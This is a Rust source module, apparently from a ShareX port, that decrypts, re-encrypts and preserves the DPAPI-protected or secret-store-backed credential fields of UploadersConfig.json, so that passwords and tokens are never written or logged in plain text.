//! Values legacy ShareX saved encrypted in `UploadersConfig.json` (`JsonEncrypt`, `DPAPIEncryptedStringValueProvider`).
//!
//! ShareX on Windows saves every `[JsonEncrypt]` field of `UploadersConfig` (FTP passwords, API keys, OAuth tokens and
//! others) as `$DPAPIEncrypted$` followed by the base64 of `ProtectedData.Protect(UTF-8 value, no entropy,
//! CurrentUser)`. Loading such a file:
//!
//! - On Windows the value is decrypted with the same call, as ShareX does.
//! - When it cannot be decrypted (another user or computer, or not Windows), it is emptied in memory, as ShareX sets
//!   it to null, so an encrypted blob is never sent as a credential. An upload to a destination whose credential this
//!   is fails with a message that asks for it again ([`refusal`]).
//!
//! Saving puts the original encrypted value back for every value the user did not change ([`LegacySecrets`]), so the
//! file stays readable by ShareX on Windows and a password is not written in plain text where it was encrypted.
//! Neither the values nor the encrypted blobs are logged.
//!
//! On Windows the values C# marks `[JsonEncrypt]` are encrypted again when they are saved ([`protect`]), so a
//! password or a token that the user entered in the destination settings is never written in plain text. Elsewhere
//! there is no DPAPI, so the values stay as they are and the file's permissions keep them private.

use crate::UploadersConfig;
use base64::Engine as _;
use serde_json::Value;
use sha2::{Digest, Sha256};
use std::collections::BTreeSet;
use sharex_l10n::{tr, uploaders as s};

/// The tag `DPAPIEncryptedStringValueProvider` puts before the base64 of the encrypted value.
pub const PREFIX: &str = "$DPAPIEncrypted$";

/// The members of `UploadersConfig.json` that C# saves encrypted (`[JsonEncrypt]`), as the paths to them in the
/// file. `*` is every item of a list of accounts.
///
/// The list is the C# attributes, not a guess from the names: `legacy/ShareX.UploadersLib/UploadersConfig.cs` (the
/// members of `UploadersConfig` itself), `FileUploaders/AmazonS3Settings.cs` (`SecretAccessKey`),
/// `FileUploaders/FTPAccount.cs` (`Password`, `Passphrase`), `FileUploaders/ImgFish.cs` (`APIKey`),
/// `FileUploaders/Lambda.cs` (`UserAPIKey`), `FileUploaders/LobFile.cs` (`UserAPIKey`),
/// `FileUploaders/LocalhostAccount.cs` (`Password`), `FileUploaders/PlikSettings.cs` (`APIKey`, `Password`),
/// `FileUploaders/Pushbullet.cs` (`UserAPIKey`), `ImageUploaders/CheveretoUploader.cs` (`APIKey`),
/// `ImageUploaders/ImageShackUploader.cs` (`Password`), `OAuth/OAuth2Token.cs` (`access_token`, `refresh_token`),
/// `OAuth/OAuthInfo.cs` (`AuthSecret`, `AuthVerifier`, `UserSecret`), `TextUploaders/Pastebin.cs` (`Password`,
/// `UserKey`), `TextUploaders/PrivateBin.cs` (`Password`, `PastePassword`) and
/// `URLShorteners/KuttURLShortener.cs` (`APIKey`, `Password`).
pub(crate) const ENCRYPTED_MEMBERS: &[&[&str]] = &[
    // `UploadersConfig` itself.
    &["VgymeUserKey"],
    &["Paste_eeUserKey"],
    &["UpasteUserKey"],
    &["OneTimeSecretAPIKey"],
    &["PuushAPIKey"],
    &["SendSpacePassword"],
    &["MegaPassword"],
    &["MegaSessionID"],
    &["MegaMasterKey"],
    &["LocalhostrPassword"],
    &["EmailPassword"],
    &["OwnCloudPassword"],
    &["MediaFirePassword"],
    &["SulAPIKey"],
    &["SeafileAuthToken"],
    &["SeafileEncryptedLibraryPassword"],
    &["SeafileSharePassword"],
    &["StreamablePassword"],
    &["AzureStorageAccountAccessKey"],
    &["B2ApplicationKey"],
    &["ImmichAPIKey"],
    &["YourlsSignature"],
    &["YourlsPassword"],
    &["PolrAPIKey"],
    &["FirebaseWebAPIKey"],
    // The settings of a destination.
    &["AmazonS3Settings", "SecretAccessKey"],
    &["CheveretoUploader", "APIKey"],
    &["ImageShackSettings", "Password"],
    &["ImgFishSettings", "APIKey"],
    &["KuttSettings", "APIKey"],
    &["KuttSettings", "Password"],
    &["LambdaSettings", "UserAPIKey"],
    &["LithiioSettings", "UserAPIKey"],
    &["PastebinSettings", "Password"],
    &["PastebinSettings", "UserKey"],
    &["PlikSettings", "APIKey"],
    &["PlikSettings", "Password"],
    &["PrivateBinSettings", "Password"],
    &["PrivateBinSettings", "PastePassword"],
    &["PushbulletSettings", "UserAPIKey"],
    // The accounts of a list.
    &["FTPAccountList", "*", "Password"],
    &["FTPAccountList", "*", "Passphrase"],
    &["LocalhostAccountList", "*", "Password"],
    // The sign-ins: `OAuth2Info.Token` (`OAuth2Token`) and `OAuthInfo`.
    &["ImgurOAuth2Info", "Token", "access_token"],
    &["ImgurOAuth2Info", "Token", "refresh_token"],
    &["GistOAuth2Info", "Token", "access_token"],
    &["GistOAuth2Info", "Token", "refresh_token"],
    &["DropboxOAuth2Info", "Token", "access_token"],
    &["DropboxOAuth2Info", "Token", "refresh_token"],
    &["OneDriveV2OAuth2Info", "Token", "access_token"],
    &["OneDriveV2OAuth2Info", "Token", "refresh_token"],
    &["GoogleDriveOAuth2Info", "Token", "access_token"],
    &["GoogleDriveOAuth2Info", "Token", "refresh_token"],
    &["BoxOAuth2Info", "Token", "access_token"],
    &["BoxOAuth2Info", "Token", "refresh_token"],
    &["YouTubeOAuth2Info", "Token", "access_token"],
    &["YouTubeOAuth2Info", "Token", "refresh_token"],
    &["GoogleCloudStorageOAuth2Info", "Token", "access_token"],
    &["GoogleCloudStorageOAuth2Info", "Token", "refresh_token"],
    &["BitlyOAuth2Info", "Token", "access_token"],
    &["BitlyOAuth2Info", "Token", "refresh_token"],
    &["FlickrOAuthInfo", "AuthSecret"],
    &["FlickrOAuthInfo", "AuthVerifier"],
    &["FlickrOAuthInfo", "UserSecret"],
];

/// The tag of a value kept in the system's secret store (Keychain on macOS, the Secret Service on Linux), followed by
/// the id of its entry there (#1282). C# has no DPAPI off Windows and writes these values in plain text; ShareX keeps
/// them out of `UploadersConfig.json`, which `Documents/ShareX` puts in cloud sync and backups.
pub const STORE_PREFIX: &str = "$ShareXSecretStore$";

/// The secret store's service and the account an entry is kept under.
const STORE_SERVICE: &str = crate::oauth::secrets::DEFAULT_SERVICE_NAME;

/// The account a value of the settings file is kept under in the secret store.
pub fn store_account(id: &str) -> String {
    format!("UploadersConfig:{id}")
}

/// Whether saving puts the values in the secret store: off until a run asks for it ([`set_up_secret_store`]), so a
/// test that saves the settings never writes to the user's Keychain.
static STORE_REQUESTED: std::sync::atomic::AtomicBool = std::sync::atomic::AtomicBool::new(false);

/// Set in the sandbox, which leaves the store off on purpose.
static STORE_LEFT_OFF: std::sync::atomic::AtomicBool = std::sync::atomic::AtomicBool::new(false);

/// Whether a run with these paths keeps its secrets in the system's secret store: every run but the sandbox.
pub fn uses_secret_store(paths: &sharex_core::paths::AppPaths) -> bool {
    !paths.sandbox
}

/// Called by whatever loads the settings and may save them (the app and the `sharex` verbs), before it does. Off
/// Windows, keeps the `[JsonEncrypt]` values in the system's secret store when they are saved. The store is first
/// asked at the first save, not at start: where it does not answer (a Linux session without a Secret Service), the
/// values stay in the file, readable by its owner only, as before. Windows encrypts them with DPAPI instead.
pub fn set_up_secret_store(paths: &sharex_core::paths::AppPaths) {
    if uses_secret_store(paths) {
        STORE_REQUESTED.store(!crate::sys::HAS_DPAPI, std::sync::atomic::Ordering::Relaxed);
    } else {
        STORE_LEFT_OFF.store(true, std::sync::atomic::Ordering::Relaxed);
    }
}

/// Whether the secret store was asked for and answers (asked once).
fn store_available() -> bool {
    // The tests set a store of their own: it answers, and the probe of the operating system's store is not made.
    if crate::sys::has_test_secret_store() {
        return STORE_REQUESTED.load(std::sync::atomic::Ordering::Relaxed);
    }
    static AVAILABLE: std::sync::OnceLock<bool> = std::sync::OnceLock::new();
    STORE_REQUESTED.load(std::sync::atomic::Ordering::Relaxed)
        && *AVAILABLE.get_or_init(|| crate::sys::os_secret_get(STORE_SERVICE, &store_account("probe")).is_ok())
}

/// Whether saving may encrypt the `[JsonEncrypt]` values: DPAPI on Windows, the secret store where it was asked for.
pub(crate) fn protects() -> bool {
    crate::sys::HAS_DPAPI || STORE_REQUESTED.load(std::sync::atomic::Ordering::Relaxed)
}

/// The id of a [`STORE_PREFIX`] value, when it is one this writes (32 lower-case hex digits).
fn store_id(value: &str) -> Option<&str> {
    value.strip_prefix(STORE_PREFIX).filter(|id| id.len() == 32 && id.bytes().all(|b| b.is_ascii_digit() || (b'a'..=b'f').contains(&b)))
}

/// Puts `text` in the secret store under a new id and returns the value the file holds instead.
fn store_protect_value(text: &str) -> Option<String> {
    let mut id = [0u8; 16];
    crate::sys::os_random(&mut id).ok()?;
    let id: String = id.iter().map(|b| format!("{b:02x}")).collect();
    crate::sys::os_secret_set(STORE_SERVICE, &store_account(&id), text).ok()?;
    Some(format!("{STORE_PREFIX}{id}"))
}

/// Removes the secret store entries of the values `before` held that `after` no longer holds (a value the user
/// changed is stored under a new id). A failure only leaves an entry behind.
pub(crate) fn forget_replaced(before: &LegacySecrets, after: &LegacySecrets) {
    for id in replaced_store_ids(before, after) {
        let _ = crate::sys::os_secret_delete(STORE_SERVICE, &store_account(&id));
    }
}

/// The secret store ids `before` held, or had retired, that `after` does not hold.
fn replaced_store_ids(before: &LegacySecrets, after: &LegacySecrets) -> Vec<String> {
    let kept: BTreeSet<&str> = after.entries.iter().filter_map(|e| store_id(&e.blob)).collect();
    let held = before.entries.iter().filter_map(|e| store_id(&e.blob));
    let gone: BTreeSet<&str> = held.chain(before.retired.iter().map(String::as_str)).filter(|id| !kept.contains(id)).collect();
    gone.into_iter().map(str::to_string).collect()
}

/// Whether a settings value is one legacy ShareX saved encrypted, or one ShareX keeps in the secret store.
pub fn is_protected(value: &str) -> bool {
    value.starts_with(PREFIX) || value.starts_with(STORE_PREFIX)
}

/// The encrypted bytes of a protected value: the base64 after [`PREFIX`] (`Convert.FromBase64String`, which skips
/// white space). `None` when the value is not protected, the base64 is invalid or there is nothing after the tag.
pub fn payload(value: &str) -> Option<Vec<u8>> {
    let encoded: String = value.strip_prefix(PREFIX)?.chars().filter(|c| !c.is_whitespace()).collect();
    let bytes = base64::engine::general_purpose::STANDARD.decode(encoded).ok()?;
    (!bytes.is_empty()).then_some(bytes)
}

/// The text of a protected value (`DPAPI.Decrypt`), on Windows for the user that saved it. `None` when it cannot be
/// read here: not Windows, another user or computer, or a damaged value.
pub fn unprotect(value: &str) -> Option<String> {
    if value.starts_with(STORE_PREFIX) {
        return crate::sys::os_secret_get(STORE_SERVICE, &store_account(store_id(value)?)).ok().flatten();
    }
    let blob = payload(value)?;
    String::from_utf8(crate::sys::dpapi_unprotect(&blob)?).ok()
}

/// The value as C# writes it: the tag and the base64 of the encrypted bytes
/// (`DPAPIEncryptedStringValueProvider.GetValue`). `None` when the value cannot be encrypted.
pub(crate) fn protect_value(text: &str) -> Option<String> {
    let blob = crate::sys::dpapi_protect(text.as_bytes())?;
    Some(format!("{PREFIX}{}", base64::engine::general_purpose::STANDARD.encode(blob)))
}

/// Encrypts the values of the members C# saves encrypted ([`ENCRYPTED_MEMBERS`]), as
/// `DPAPIEncryptedStringValueProvider` does: the value becomes the tag and the base64 of the encrypted bytes.
///
/// A value that cannot be encrypted is never written in plain text: the encrypted value from the file is kept when
/// there is one, else the value is written empty. `old_blob` gives the encrypted value of the file for a path.
/// Returns the paths of the values that could not be encrypted.
fn protect_tree(
    value: &mut Value,
    restored: &BTreeSet<String>,
    protect: &dyn Fn(&str) -> Option<String>,
    old_blob: &dyn Fn(&str) -> Option<String>,
) -> Vec<String> {
    let mut failed = Vec::new();
    for path in ENCRYPTED_MEMBERS {
        let mut pointer = String::new();
        protect_path(value, path, &mut pointer, restored, protect, old_blob, &mut failed);
    }
    failed
}

/// Encrypts the value at `path` in `value`, which is at `pointer` in the file.
fn protect_path(
    value: &mut Value,
    path: &[&str],
    pointer: &mut String,
    restored: &BTreeSet<String>,
    protect: &dyn Fn(&str) -> Option<String>,
    old_blob: &dyn Fn(&str) -> Option<String>,
    failed: &mut Vec<String>,
) {
    let Some((head, rest)) = path.split_first() else { return };
    match value {
        Value::Object(map) => {
            let Some(slot) = map.get_mut(*head) else { return };
            let len = pointer.len();
            pointer.push('/');
            pointer.push_str(head);
            if rest.is_empty() {
                protect_at(slot, pointer, restored, protect, old_blob, failed);
            } else {
                protect_path(slot, rest, pointer, restored, protect, old_blob, failed);
            }
            pointer.truncate(len);
        }
        // `*` is every item of a list of accounts.
        Value::Array(items) if *head == "*" => {
            for (i, item) in items.iter_mut().enumerate() {
                let len = pointer.len();
                pointer.push('/');
                pointer.push_str(&i.to_string());
                if rest.is_empty() {
                    protect_at(item, pointer, restored, protect, old_blob, failed);
                } else {
                    protect_path(item, rest, pointer, restored, protect, old_blob, failed);
                }
                pointer.truncate(len);
            }
        }
        _ => {}
    }
}

/// Encrypts the value at `pointer`, unless it is empty or was restored unchanged from [`LegacySecrets`].
fn protect_at(
    slot: &mut Value,
    pointer: &str,
    restored: &BTreeSet<String>,
    protect: &dyn Fn(&str) -> Option<String>,
    old_blob: &dyn Fn(&str) -> Option<String>,
    failed: &mut Vec<String>,
) {
    let Some(text) = slot.as_str() else { return };
    // C# writes an empty value as it is; only blobs restored by `LegacySecrets::restore` stay as they are so a
    // user-entered or server-returned `$DPAPIEncrypted$` string still gets DPAPI-encrypted on Windows.
    if text.is_empty() || restored.contains(pointer) {
        return;
    }
    match protect(text) {
        Some(encrypted) => *slot = Value::String(encrypted),
        None => {
            failed.push(pointer.to_string());
            // The value is never written in plain text: the encrypted value of the file is kept, or the value is
            // written empty when there is none.
            *slot = Value::String(old_blob(pointer).unwrap_or_default());
        }
    }
}

/// A protected value found in a settings file.
#[derive(Clone, PartialEq, Eq)]
pub(crate) struct Found {
    /// The JSON pointer of the value.
    pub pointer: String,
    /// The value as it is in the file, tag included.
    pub blob: String,
    /// Whether it was decrypted (else it was emptied).
    pub readable: bool,
}

/// Replaces every protected string at an [`ENCRYPTED_MEMBERS`] path in `value` with its text from `unprotect`, or
/// with an empty string when that gives none, and lists them. Strings outside [`ENCRYPTED_MEMBERS`] are never touched.
pub(crate) fn unprotect_tree(value: &mut Value, unprotect: &dyn Fn(&str) -> Option<String>) -> Vec<Found> {
    let mut found = Vec::new();
    for path in ENCRYPTED_MEMBERS {
        let mut pointer = String::new();
        unprotect_path(value, path, &mut pointer, unprotect, &mut found);
    }
    found
}

fn unprotect_path(
    value: &mut Value,
    path: &[&str],
    pointer: &mut String,
    unprotect: &dyn Fn(&str) -> Option<String>,
    found: &mut Vec<Found>,
) {
    let Some((head, rest)) = path.split_first() else { return };
    match value {
        Value::Object(map) => {
            let Some(slot) = map.get_mut(*head) else { return };
            let len = pointer.len();
            pointer.push('/');
            pointer.push_str(head);
            if rest.is_empty() {
                unprotect_at(slot, pointer, unprotect, found);
            } else {
                unprotect_path(slot, rest, pointer, unprotect, found);
            }
            pointer.truncate(len);
        }
        Value::Array(items) if *head == "*" => {
            for (i, item) in items.iter_mut().enumerate() {
                let len = pointer.len();
                pointer.push('/');
                pointer.push_str(&i.to_string());
                if rest.is_empty() {
                    unprotect_at(item, pointer, unprotect, found);
                } else {
                    unprotect_path(item, rest, pointer, unprotect, found);
                }
                pointer.truncate(len);
            }
        }
        _ => {}
    }
}

fn unprotect_at(slot: &mut Value, pointer: &str, unprotect: &dyn Fn(&str) -> Option<String>, found: &mut Vec<Found>) {
    let Value::String(s) = slot else { return };
    if !is_protected(s) {
        return;
    }
    let text = unprotect(s);
    let readable = text.is_some();
    let blob = std::mem::replace(s, text.unwrap_or_default());
    found.push(Found { pointer: pointer.to_string(), blob, readable });
}

/// Collects JSON pointers of every string starting with [`PREFIX`] in `value` without mutating it.
fn collect_protected_pointers(value: &Value, pointer: &mut String, out: &mut Vec<String>) {
    match value {
        Value::String(s) if is_protected(s) => out.push(pointer.clone()),
        Value::Array(items) => {
            for (i, item) in items.iter().enumerate() {
                let len = pointer.len();
                pointer.push('/');
                pointer.push_str(&i.to_string());
                collect_protected_pointers(item, pointer, out);
                pointer.truncate(len);
            }
        }
        Value::Object(map) => {
            for (key, item) in map {
                let len = pointer.len();
                pointer.push('/');
                pointer.push_str(&key.replace('~', "~0").replace('/', "~1"));
                collect_protected_pointers(item, pointer, out);
                pointer.truncate(len);
            }
        }
        _ => {}
    }
}

/// The settings as `UploadersConfig.json` holds them, OAuth secrets included (as `save` writes them).
pub(crate) fn legacy_value(config: &UploadersConfig) -> serde_json::Result<Value> {
    let _legacy = crate::oauth::legacy_file_guard();
    serde_json::to_value(config)
}

/// The encrypted values of the loaded `UploadersConfig.json`, kept so that saving writes them back unchanged. Holds
/// the encrypted blobs and digests of the values, never the values; its `Debug` shows neither.
#[derive(Clone, Default, PartialEq, Eq)]
pub struct LegacySecrets {
    entries: Vec<Entry>,
    /// Pointers where the user explicitly entered a [`PREFIX`]-prefixed secret on a DPAPI platform,
    /// stored as `(pointer, sha256(value))` so [`refusal`] does not block uploads before save/restart.
    entered: Vec<(String, [u8; 32])>,
    /// Secret store ids of entries that an edit, a sign-out or a removed account dropped, so that the next save can
    /// remove them from the store.
    retired: Vec<String>,
    /// The pointers of the values the user cleared (an edit, a sign-out, a removed account): they are not taken back
    /// from the file when another process wrote there in the meantime (#1817).
    cleared: Vec<String>,
    /// The prefixes of values the user cleared via [`Self::forget_prefix`], remembered even when `entries` was
    /// empty (e.g. plaintext / no secret store) (#1817).
    cleared_prefixes: Vec<String>,
}

#[derive(Clone, PartialEq, Eq)]
struct Entry {
    pointer: String,
    blob: String,
    readable: bool,
    /// The digest of the value as loaded (the decrypted text, or empty).
    value: [u8; 32],
    /// For a value inside a list (an FTP account), the digest of what identifies its list item ([`item_digest`]), so
    /// that a blob is never put back into another account after the list changed.
    item: Option<[u8; 32]>,
}

impl std::fmt::Debug for LegacySecrets {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        f.debug_struct("LegacySecrets")
            .field("protected", &self.entries.len())
            .field("unreadable", &self.unreadable().collect::<Vec<_>>())
            .finish()
    }
}

fn digest(bytes: &[u8]) -> [u8; 32] {
    Sha256::digest(bytes).into()
}

/// The pointer of the parent of `pointer` and its last token (unescaped).
fn split_pointer(pointer: &str) -> Option<(&str, String)> {
    let (parent, last) = pointer.rsplit_once('/')?;
    Some((parent, last.replace("~1", "/").replace("~0", "~")))
}

/// The fields that identify an account of a list of accounts: where it connects and as whom. Renaming the account
/// or changing its other settings keeps its encrypted password; a different server or user name does not get it.
fn identity_keys(list: &str) -> Option<&'static [&'static str]> {
    match list {
        "FTPAccountList" => Some(&["Protocol", "Host", "Port", "Username"]),
        "LocalhostAccountList" => Some(&["LocalhostRoot", "Port", "UserName"]),
        _ => None,
    }
}

/// The digest of what identifies the list item that holds `pointer`, when the value is inside a list: its
/// [`identity_keys`] for a list of accounts, otherwise the whole item without the value.
fn item_digest(normalized: &Value, pointer: &str) -> Option<[u8; 32]> {
    let tokens: Vec<&str> = pointer.split('/').skip(1).collect();
    // The deepest array on the path: the item is the element of it the value is in.
    let mut current = normalized;
    let mut item_end = None;
    for (i, token) in tokens.iter().enumerate() {
        let is_array = current.is_array();
        current = match current {
            Value::Array(items) => items.get(token.parse::<usize>().ok()?)?,
            Value::Object(map) => map.get(&token.replace("~1", "/").replace("~0", "~"))?,
            _ => return None,
        };
        if is_array {
            item_end = Some(i + 1);
        }
    }
    let end = item_end?;
    let item_pointer: String = tokens[..end].iter().map(|t| format!("/{t}")).collect();
    let mut item = normalized.pointer(&item_pointer)?.clone();
    if let Some(keys) = end.checked_sub(2).and_then(|i| tokens.get(i)).and_then(|list| identity_keys(list)) {
        let identity: Vec<&Value> = keys.iter().map(|k| item.get(*k).unwrap_or(&Value::Null)).collect();
        return Some(digest(&serde_json::to_vec(&identity).ok()?));
    }
    let rest = &tokens[end..];
    if rest.is_empty() {
        // The value is the list item itself.
        return Some(digest(b""));
    }
    let inner = format!("/{}", rest.join("/"));
    let (parent, key) = split_pointer(&inner)?;
    let target = if parent.is_empty() { Some(&mut item) } else { item.pointer_mut(parent) };
    match target {
        Some(Value::Object(map)) => {
            map.remove(&key);
        }
        Some(Value::Array(items)) => {
            if let Some(slot) = key.parse::<usize>().ok().and_then(|i| items.get_mut(i)) {
                *slot = Value::Null;
            }
        }
        _ => return None,
    }
    Some(digest(&serde_json::to_vec(&item).ok()?))
}

impl LegacySecrets {
    /// Records the values `found` in the file, from the loaded settings serialized as they are saved
    /// (`normalized`). A value the settings did not keep is dropped: it cannot be written back.
    pub(crate) fn build(normalized: &Value, found: Vec<Found>) -> Self {
        let entries = found
            .into_iter()
            .filter_map(|f| {
                let value = normalized.pointer(&f.pointer)?.as_str()?;
                Some(Entry {
                    value: digest(value.as_bytes()),
                    item: item_digest(normalized, &f.pointer),
                    pointer: f.pointer,
                    blob: f.blob,
                    readable: f.readable,
                })
            })
            .collect();
        Self { entries, entered: Vec::new(), retired: Vec::new(), cleared: Vec::new(), cleared_prefixes: Vec::new() }
    }

    /// Whether the loaded file had no encrypted value.
    pub fn is_empty(&self) -> bool {
        self.entries.is_empty()
    }

    /// Whether a value that was loaded, or dropped since, is kept in the secret store.
    fn holds_store_ids(&self) -> bool {
        !self.retired.is_empty() || self.entries.iter().any(|e| store_id(&e.blob).is_some())
    }

    /// How many encrypted values were loaded, and how many of them could not be read here.
    pub fn counts(&self) -> (usize, usize) {
        (self.entries.len(), self.entries.iter().filter(|e| !e.readable).count())
    }

    /// The JSON pointers of the encrypted values that could not be read here (emptied in memory).
    pub fn unreadable(&self) -> impl Iterator<Item = &str> {
        self.entries.iter().filter(|e| !e.readable).map(|e| e.pointer.as_str())
    }

    /// Puts the encrypted value back into `normalized` (the settings about to be saved) wherever the value is still
    /// the one that was loaded, in the same list item, and returns the JSON pointers that were restored.
    /// A value the user changed is saved as it is now.
    pub(crate) fn restore(&self, normalized: &mut Value) -> BTreeSet<String> {
        self.restore_where(normalized, |_| true)
    }

    /// [`Self::restore`] for the entries `keep` accepts.
    fn restore_where(&self, normalized: &mut Value, keep: impl Fn(&Entry) -> bool) -> BTreeSet<String> {
        let mut restored = BTreeSet::new();
        for e in self.entries.iter().filter(|e| keep(e)) {
            let unchanged = normalized.pointer(&e.pointer).and_then(Value::as_str).is_some_and(|v| digest(v.as_bytes()) == e.value);
            if !unchanged || item_digest(normalized, &e.pointer) != e.item {
                continue;
            }
            if let Some(slot) = normalized.pointer_mut(&e.pointer) {
                *slot = Value::String(e.blob.clone());
                restored.insert(e.pointer.clone());
            }
        }
        restored
    }

    /// Keeps the entries whose pointer `keep` accepts.
    pub(crate) fn retain(&mut self, keep: impl Fn(&str) -> bool) {
        self.entries.retain(|e| keep(&e.pointer));
        self.entered.retain(|(p, _)| keep(p));
    }

    /// Drops any remembered encrypted value at `pointer` (for example `"/MegaPassword"`), so an explicit clear or edit
    /// does not restore the old encrypted blob or keep refusing uploads.
    pub fn forget_pointer(&mut self, pointer: &str) {
        self.retire_where(|e| e.pointer == pointer);
        self.entered.retain(|(p, _)| p != pointer);
        self.clear_pointer(pointer);
    }

    /// Drops every remembered encrypted value whose pointer equals `prefix` or starts with `prefix`
    /// (for example `"/FlickrOAuthInfo/"` or `"/Mega"`).
    pub fn forget_prefix(&mut self, prefix: &str) {
        let dropped: Vec<String> = self.entries.iter().filter(|e| e.pointer.starts_with(prefix)).map(|e| e.pointer.clone()).collect();
        self.retire_where(|e| e.pointer.starts_with(prefix));
        self.entered.retain(|(p, _)| !p.starts_with(prefix));
        for pointer in dropped {
            self.clear_pointer(&pointer);
        }
        if !prefix.is_empty() && !self.cleared_prefixes.iter().any(|p| p == prefix) {
            self.cleared_prefixes.push(prefix.to_string());
        }
    }

    /// Remembers that the value at `pointer` was cleared by the user, so that the merge with the file on disk does not
    /// take it back from there (#1817).
    fn clear_pointer(&mut self, pointer: &str) {
        if !self.cleared.iter().any(|p| p == pointer) {
            self.cleared.push(pointer.to_string());
        }
    }

    /// Whether the value at `pointer` was cleared by the user.
    fn is_cleared(&self, pointer: &str) -> bool {
        self.cleared.iter().any(|p| p == pointer)
            || self.cleared_prefixes.iter().any(|prefix| pointer.starts_with(prefix))
    }

    /// Whether a value of the account at `key` was cleared by the user (a sign-out), so that the merge with the
    /// file on disk does not take the account back from there (#1817).
    fn is_cleared_under(&self, key: &str) -> bool {
        let path = format!("/{key}");
        let slash = format!("{path}/");
        self.cleared.iter().any(|p| p == &path || p.starts_with(&slash))
            || self.cleared_prefixes.iter().any(|prefix| {
                let trimmed = prefix.trim_end_matches('/');
                trimmed == path || prefix.starts_with(&slash) || slash.starts_with(prefix.as_str())
            })
    }

    /// The entry of the value at `pointer`, when the file had one.
    fn entry(&self, pointer: &str) -> Option<&Entry> {
        self.entries.iter().find(|e| e.pointer == pointer)
    }

    /// Whether the file holds the secret store entry `id`.
    fn holds_store_id(&self, id: &str) -> bool {
        self.entries.iter().any(|e| store_id(&e.blob) == Some(id))
    }

    /// Takes the value another process wrote at `pointer`: the blob of the file and the text it holds (#1817).
    fn adopt(&mut self, pointer: &str, blob: &str, text: &str, item: Option<[u8; 32]>) {
        let value = digest(text.as_bytes());
        match self.entries.iter_mut().find(|e| e.pointer == pointer) {
            Some(entry) => {
                entry.blob = blob.to_string();
                entry.value = value;
                entry.readable = true;
                entry.item = item;
            }
            None => self.entries.push(Entry {
                pointer: pointer.to_string(),
                blob: blob.to_string(),
                readable: true,
                value,
                item,
            }),
        }
    }

    /// Drops the entry at `pointer`, so that its value is stored again under a new id instead of pointing at an entry
    /// that is gone (#1817).
    fn drop_entry(&mut self, pointer: &str) {
        let retired = &mut self.retired;
        self.entries.retain(|e| {
            if e.pointer == pointer {
                retired.extend(store_id(&e.blob).map(str::to_string));
                return false;
            }
            true
        });
    }

    /// Drops the entries `gone` accepts and remembers their secret store ids for the next save.
    fn retire_where(&mut self, gone: impl Fn(&Entry) -> bool) {
        let retired = &mut self.retired;
        self.entries.retain(|e| {
            let drop = gone(e);
            if drop {
                retired.extend(store_id(&e.blob).map(str::to_string));
            }
            !drop
        });
    }

    /// Records that `value` at `pointer` was explicitly entered by the user (e.g. a literal password starting with
    /// [`PREFIX`] on Windows), so [`refusal`] allows it until it is DPAPI-encrypted on save.
    pub fn mark_entered(&mut self, pointer: &str, value: &str) {
        self.entered.retain(|(p, _)| p != pointer);
        if !value.is_empty() {
            self.entered.push((pointer.to_string(), digest(value.as_bytes())));
        }
    }

    /// Whether the current in-memory value at `pointer` is a known decrypted or user-entered secret rather than an
    /// unreadable or smuggled encrypted blob.
    fn is_readable_in_memory(&self, normalized: &Value, pointer: &str) -> bool {
        let Some(in_memory) = normalized.pointer(pointer).and_then(Value::as_str) else {
            return false;
        };
        let d = digest(in_memory.as_bytes());
        self.entered.iter().any(|(p, h)| p == pointer && *h == d)
            || self.entries.iter().any(|e| {
                e.pointer == pointer && e.readable && e.value == d && item_digest(normalized, pointer) == e.item
            })
    }

    /// Updates remembered pointers when item `index` is removed from the array at `list_key`
    /// (for example `"FTPAccountList"` or `"LocalhostAccountList"`): drops `/{list_key}/{index}/...` and shifts every
    /// `/{list_key}/{k}/...` with `k > index` down to `k - 1`.
    pub fn remove_list_item(&mut self, list_key: &str, index: usize) {
        let list_key = list_key.trim_start_matches('/');
        let head = format!("/{list_key}/");
        let retired = &mut self.retired;
        let mut dropped: Vec<String> = Vec::new();
        self.entries.retain_mut(|e| {
            let keep = shift_list_pointer(&mut e.pointer, &head, list_key, index);
            if !keep {
                retired.extend(store_id(&e.blob).map(str::to_string));
                dropped.push(e.pointer.clone());
            }
            keep
        });
        self.entered.retain_mut(|(p, _)| shift_list_pointer(p, &head, list_key, index));
        for pointer in dropped {
            self.clear_pointer(&pointer);
        }
    }

    /// Copies remembered secret provenance from `source_index` to `dest_index` under `list_key`
    /// when an account is duplicated.
    pub fn duplicate_list_item(&mut self, list_key: &str, source_index: usize, dest_index: usize) {
        if source_index == dest_index {
            return;
        }
        let list_key = list_key.trim_start_matches('/');
        let cloned_entries: Vec<Entry> = self
            .entries
            .iter()
            .filter_map(|e| {
                remap_list_index(&e.pointer, list_key, source_index, dest_index).map(|pointer| Entry {
                    pointer,
                    blob: e.blob.clone(),
                    readable: e.readable,
                    value: e.value,
                    item: e.item,
                })
            })
            .collect();
        self.entries
            .retain(|e| remap_list_index(&e.pointer, list_key, dest_index, dest_index).is_none());
        self.entries.extend(cloned_entries);

        let cloned_entered: Vec<(String, [u8; 32])> = self
            .entered
            .iter()
            .filter_map(|(p, d)| remap_list_index(p, list_key, source_index, dest_index).map(|np| (np, *d)))
            .collect();
        self.entered
            .retain(|(p, _)| remap_list_index(p, list_key, dest_index, dest_index).is_none());
        self.entered.extend(cloned_entered);
    }

    /// Rebuilds the remembered entries after `saved_value` is written for `normalized` (the in-memory settings).
    fn refreshed(&self, normalized: &Value, saved_value: &Value, restored: &BTreeSet<String>) -> Self {
        let mut scan = saved_value.clone();
        let found_in_saved = unprotect_tree(&mut scan, &|_| None);
        let found = found_in_saved
            .into_iter()
            .map(|mut f| {
                let in_memory = normalized.pointer(&f.pointer).and_then(Value::as_str).unwrap_or("");
                let protected_on_save = !restored.contains(&f.pointer) && f.blob != in_memory;
                f.readable = if !in_memory.is_empty() && (!is_protected(in_memory) || protected_on_save) {
                    true
                } else {
                    self.entries
                        .iter()
                        .find(|e| e.pointer == f.pointer && e.blob == f.blob)
                        .is_some_and(|e| e.readable)
                };
                f
            })
            .collect();
        Self::build(normalized, found)
    }

    /// The encrypted values of the file, as the path to them and the value, for the entries that still belong to
    /// the list item they were in: an account that was renamed keeps its encrypted value, an account that now points
    /// at another server does not get the value of the old one.
    fn blobs(&self, normalized: &Value) -> Vec<(String, String)> {
        self.entries
            .iter()
            .filter(|e| e.item == item_digest(normalized, &e.pointer))
            .map(|e| (e.pointer.clone(), e.blob.clone()))
            .collect()
    }
}

/// Drops pointers for item `index` under `/{list_key}/` and decrements indices above `index`.
